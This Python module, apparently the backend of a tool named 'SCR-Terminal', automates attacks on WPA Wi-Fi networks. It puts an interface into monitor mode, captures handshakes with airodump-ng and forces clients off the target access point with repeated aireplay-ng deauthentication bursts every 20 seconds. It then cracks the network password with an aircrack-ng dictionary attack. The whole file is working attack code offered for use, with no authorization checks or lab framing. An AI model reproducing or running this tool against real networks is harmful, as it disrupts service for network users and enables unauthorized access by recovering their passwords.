#!/usr/bin/env python3
"""
SCR-Terminal - WPA Handshake Capture & Brute-Force Engine
Uses airodump-ng/aircrack-ng for real handshake capture and dictionary attack.
Requires: sudo apt install aircrack-ng
"""

import subprocess
import threading
import time
import os
import glob

# ─────────────────────────────────────────────────────────────────────────────
# Global State
# ─────────────────────────────────────────────────────────────────────────────

CAPTURES_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), "captures")
os.makedirs(CAPTURES_DIR, exist_ok=True)

_hs_state = {}
# { bssid: { "active": bool, "log": [...], "status": str, "cap_file": str } }

_bf_state = {}
# { bssid: { "active": bool, "log": [...], "status": str, "result": str } }

_hs_threads = {}
_bf_threads = {}

# ─────────────────────────────────────────────────────────────────────────────
# Helpers
# ─────────────────────────────────────────────────────────────────────────────

def _ts():
    return time.strftime("%H:%M:%S")

def _safe_bssid(bssid: str) -> str:
    return bssid.replace(":", "-")

def _log(state_dict, bssid, msg):
    entry = f"[{_ts()}] {msg}"
    state_dict.setdefault(bssid, {}).setdefault("log", []).append(entry)
    if len(state_dict[bssid]["log"]) > 300:
        state_dict[bssid]["log"].pop(0)

# ─────────────────────────────────────────────────────────────────────────────
# Wireless Interface Helper
# ─────────────────────────────────────────────────────────────────────────────

def _get_monitor_iface():
    """Returns first wireless interface (monitor capable)."""
    try:
        for iface in sorted(os.listdir("/sys/class/net")):
            if os.path.exists(f"/sys/class/net/{iface}/wireless") or \
               os.path.exists(f"/sys/class/net/{iface}/phy80211"):
                return iface
    except Exception:
        pass
    return "wlan0"

def _set_monitor(iface):
    try:
        subprocess.run(["sudo", "ip", "link", "set", iface, "down"], capture_output=True)
        subprocess.run(["sudo", "iw", "dev", iface, "set", "type", "monitor"], capture_output=True)
        subprocess.run(["sudo", "ip", "link", "set", iface, "up"], capture_output=True)
        return True
    except Exception:
        return False

def _set_managed(iface):
    try:
        subprocess.run(["sudo", "ip", "link", "set", iface, "down"], capture_output=True)
        subprocess.run(["sudo", "iw", "dev", iface, "set", "type", "managed"], capture_output=True)
        subprocess.run(["sudo", "ip", "link", "set", iface, "up"], capture_output=True)
    except Exception:
        pass

# ─────────────────────────────────────────────────────────────────────────────
# Handshake Capture
# ─────────────────────────────────────────────────────────────────────────────

def _capture_worker(bssid: str, channel: int, ssid: str, iface: str):
    state = _hs_state[bssid]
    safe  = _safe_bssid(bssid)
    cap_prefix = os.path.join(CAPTURES_DIR, f"hs_{safe}")

    _log(_hs_state, bssid, f"[*] Starting handshake capture for {ssid} ({bssid})")
    _log(_hs_state, bssid, f"[*] Interface: {iface} | Channel: {channel}")
    _log(_hs_state, bssid, f"[*] Setting monitor mode...")

    if not _set_monitor(iface):
        _log(_hs_state, bssid, "[!] Failed to set monitor mode. Trying anyway...")
    else:
        _log(_hs_state, bssid, "[+] Monitor mode active.")

    _log(_hs_state, bssid, f"[*] Launching airodump-ng on CH {channel}...")
    state["status"] = "CAPTURING"

    dump_proc = None

    def _send_deauth():
        """Sends a deauth burst via aireplay-ng (isolated — never raises to outer scope)."""
        try:
            _log(_hs_state, bssid, "[*] Sending deauth burst to force client reconnect...")
            proc = subprocess.Popen(
                ["sudo", "aireplay-ng", "--deauth", "5", "-a", bssid, iface],
                stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True
            )
            # Wait max 12s — if it doesn't finish, kill it cleanly
            try:
                proc.communicate(timeout=12)
                _log(_hs_state, bssid, "[*] Deauth burst sent. Listening for handshake...")
            except subprocess.TimeoutExpired:
                proc.kill()
                _log(_hs_state, bssid, "[~] Deauth burst timeout — continuing capture...")
        except FileNotFoundError:
            _log(_hs_state, bssid, "[!] aireplay-ng not found. Install: sudo apt install aircrack-ng")
        except Exception as e:
            _log(_hs_state, bssid, f"[~] Deauth warning (non-fatal): {e}")

    try:
        # ── Launch airodump-ng ───────────────────────────────────────────
        dump_cmd = [
            "sudo", "airodump-ng",
            "--bssid", bssid,
            "--channel", str(channel),
            "--write", cap_prefix,
            "--output-format", "pcap",
            "--write-interval", "1",
            iface
        ]
        dump_proc = subprocess.Popen(
            dump_cmd,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True
        )
        state["_dump_proc"] = dump_proc
        _log(_hs_state, bssid, f"[*] airodump-ng started (PID {dump_proc.pid})")

        # ── Initial deauth after 2s stabilization ───────────────────────
        time.sleep(2)
        if state["active"]:
            _send_deauth()   # isolated — cannot abort outer try/finally

        # ── Monitor loop: poll every 2s, re-deauth every 20s ────────────
        cap_found     = False
        timeout_sec   = 90
        elapsed       = 0
        last_deauth   = 0

        while state["active"] and elapsed < timeout_sec:
            time.sleep(2)
            elapsed     += 2
            last_deauth += 2
            _log(_hs_state, bssid, f"[~] Listening... {elapsed}s | Monitor mode: ACTIVE | CH{channel}")

            # Re-send deauth burst every 20 seconds if still no handshake
            if last_deauth >= 20:
                last_deauth = 0
                _send_deauth()

            # Check for captured pcap / cap file
            cap_files = glob.glob(cap_prefix + "*.cap") + glob.glob(cap_prefix + "*.pcap")
            if cap_files:
                cap_file = sorted(cap_files)[-1]
                try:
                    chk = subprocess.run(
                        ["aircrack-ng", cap_file],
                        capture_output=True, text=True, timeout=5
                    )
                    if "1 handshake" in chk.stdout or "handshake" in chk.stdout.lower():
                        state["cap_file"] = cap_file
                        state["status"]   = "CAPTURED"
                        cap_found = True
                        _log(_hs_state, bssid, "[+] ✅ WPA HANDSHAKE CAPTURED!")
                        _log(_hs_state, bssid, f"[+] File: {os.path.basename(cap_file)}")
                        _log(_hs_state, bssid, "[+] Use 'Save HS' to export | 'Bruteforce' to crack!")
                        break
                except subprocess.TimeoutExpired:
                    pass  # aircrack-ng check timed out, keep going
                except Exception:
                    pass

        if not cap_found and state["active"]:
            _log(_hs_state, bssid, f"[!] Timeout ({timeout_sec}s). No handshake captured.")
            _log(_hs_state, bssid, "[~] Try again or wait for a Wi-Fi client to connect.")
            state["status"] = "TIMEOUT"

    except Exception as e:
        _log(_hs_state, bssid, f"[!] Fatal capture error: {e}")
        state["status"] = "ERROR"
    finally:
        # Always stop airodump-ng and restore managed mode
        if dump_proc and dump_proc.poll() is None:
            dump_proc.terminate()
            try:
                dump_proc.wait(timeout=3)
            except Exception:
                dump_proc.kill()
        _log(_hs_state, bssid, "[*] Restoring managed mode...")
        _set_managed(iface)
        state["active"] = False
        _log(_hs_state, bssid, "[*] Capture session ended. Interface restored to managed mode.")

def start_handshake_capture(bssid: str, channel: int = 6, ssid: str = "Target", iface: str = None) -> dict:
    """Starts WPA handshake capture for the given BSSID."""
    if bssid in _hs_state and _hs_state[bssid].get("active"):
        return {"status": "already_active", "bssid": bssid}

    iface = iface or _get_monitor_iface()
    _hs_state[bssid] = {
        "active":   True,
        "log":      [],
        "status":   "STARTING",
        "cap_file": None,
        "ssid":     ssid,
        "iface":    iface
    }

    t = threading.Thread(
        target=_capture_worker,
        args=(bssid, channel, ssid, iface),
        daemon=True
    )
    _hs_threads[bssid] = t
    t.start()
    return {"status": "started", "bssid": bssid, "iface": iface}

def stop_handshake_capture(bssid: str) -> dict:
    """Stops an active handshake capture session."""
    if bssid in _hs_state:
        _hs_state[bssid]["active"] = False
        _log(_hs_state, bssid, "[*] Capture stopped by user.")
    return {"status": "stopped"}

def get_handshake_status(bssid: str) -> dict:
    """Returns current capture status and log for a BSSID."""
    if bssid not in _hs_state:
        return {"status": "idle", "log": [], "cap_file": None}
    s = _hs_state[bssid]
    return {
        "status":   s.get("status", "idle"),
        "active":   s.get("active", False),
        "log":      s.get("log", []),
        "cap_file": s.get("cap_file"),
        "ssid":     s.get("ssid", ""),
    }

def save_handshake(bssid: str) -> dict:
    """Returns path to the captured .cap file for download."""
    if bssid not in _hs_state or not _hs_state[bssid].get("cap_file"):
        return {"status": "error", "msg": "No capture file found"}
    return {"status": "ok", "file": _hs_state[bssid]["cap_file"]}

def list_captures() -> list:
    """Lists all .cap files in the captures directory."""
    files = []
    for f in sorted(glob.glob(os.path.join(CAPTURES_DIR, "*.cap")) +
                    glob.glob(os.path.join(CAPTURES_DIR, "*.pcap"))):
        size = round(os.path.getsize(f) / 1024, 1)
        files.append({"name": os.path.basename(f), "path": f, "size_kb": size})
    return files

# ─────────────────────────────────────────────────────────────────────────────
# Brute-Force (Dictionary Attack)
# ─────────────────────────────────────────────────────────────────────────────

def _bruteforce_worker(bssid: str, cap_file: str, wordlist: str):
    state = _bf_state[bssid]
    _log(_bf_state, bssid, f"[*] Starting brute-force attack")
    _log(_bf_state, bssid, f"[*] Target: {bssid}")
    _log(_bf_state, bssid, f"[*] Capture: {os.path.basename(cap_file)}")
    _log(_bf_state, bssid, f"[*] Wordlist: {wordlist}")

    if not os.path.exists(cap_file):
        _log(_bf_state, bssid, f"[!] Capture file not found: {cap_file}")
        state["status"] = "ERROR"
        state["active"] = False
        return

    if not os.path.exists(wordlist):
        _log(_bf_state, bssid, f"[!] Wordlist not found: {wordlist}")
        state["status"] = "ERROR"
        state["active"] = False
        return

    state["status"] = "RUNNING"
    try:
        proc = subprocess.Popen(
            ["aircrack-ng", "-w", wordlist, "-b", bssid, cap_file],
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True
        )
        state["_proc"] = proc

        _log(_bf_state, bssid, f"[*] aircrack-ng started (PID {proc.pid})")
        _log(_bf_state, bssid, f"[~] Cracking in progress...")

        for line in proc.stdout:
            if not state["active"]:
                break
            clean = line.strip()
            if not clean:
                continue
            # Filter useful lines only
            if any(k in clean.lower() for k in ["key found", "tested", "current", "master", "keys/s", "failed", "passphrase"]):
                _log(_bf_state, bssid, f"    {clean}")
                if "key found" in clean.lower():
                    state["result"] = clean
                    state["status"] = "CRACKED"
                    _log(_bf_state, bssid, f"[+] ✅ PASSWORD FOUND!")
                    _log(_bf_state, bssid, f"[+] {clean}")

        if proc.returncode is not None and proc.returncode != 0 and state["status"] == "RUNNING":
            _log(_bf_state, bssid, f"[!] aircrack-ng finished. Password NOT found in wordlist.")
            state["status"] = "NOT_FOUND"

    except FileNotFoundError:
        _log(_bf_state, bssid, f"[!] aircrack-ng not found. Run: sudo apt install aircrack-ng")
        state["status"] = "ERROR"
    except Exception as e:
        _log(_bf_state, bssid, f"[!] Error: {e}")
        state["status"] = "ERROR"
    finally:
        state["active"] = False
        _log(_bf_state, bssid, f"[*] Brute-force session ended.")

def start_bruteforce(bssid: str, wordlist: str, cap_file: str = None) -> dict:
    """Starts aircrack-ng dictionary attack against a captured handshake."""
    # If no cap file provided, find from state
    if not cap_file:
        cap_file = _hs_state.get(bssid, {}).get("cap_file")
        if not cap_file:
            # Try to find any capture for this bssid
            safe = _safe_bssid(bssid)
            files = glob.glob(os.path.join(CAPTURES_DIR, f"hs_{safe}*.cap"))
            if files:
                cap_file = sorted(files)[-1]
            else:
                return {"status": "error", "msg": "No capture file found for this BSSID. Capture handshake first."}

    if bssid in _bf_state and _bf_state[bssid].get("active"):
        return {"status": "already_active"}

    _bf_state[bssid] = {
        "active":  True,
        "log":     [],
        "status":  "STARTING",
        "result":  None
    }

    t = threading.Thread(
        target=_bruteforce_worker,
        args=(bssid, cap_file, wordlist),
        daemon=True
    )
    _bf_threads[bssid] = t
    t.start()
    return {"status": "started", "bssid": bssid, "cap_file": cap_file, "wordlist": wordlist}

def stop_bruteforce(bssid: str) -> dict:
    """Stops a running brute-force session."""
    if bssid in _bf_state:
        _bf_state[bssid]["active"] = False
        proc = _bf_state[bssid].get("_proc")
        if proc and proc.poll() is None:
            proc.terminate()
        _log(_bf_state, bssid, "[*] Brute-force stopped by user.")
    return {"status": "stopped"}

def get_bruteforce_status(bssid: str) -> dict:
    """Returns current brute-force status and log."""
    if bssid not in _bf_state:
        return {"status": "idle", "log": [], "result": None}
    s = _bf_state[bssid]
    return {
        "status": s.get("status", "idle"),
        "active": s.get("active", False),
        "log":    s.get("log", []),
        "result": s.get("result")
    }
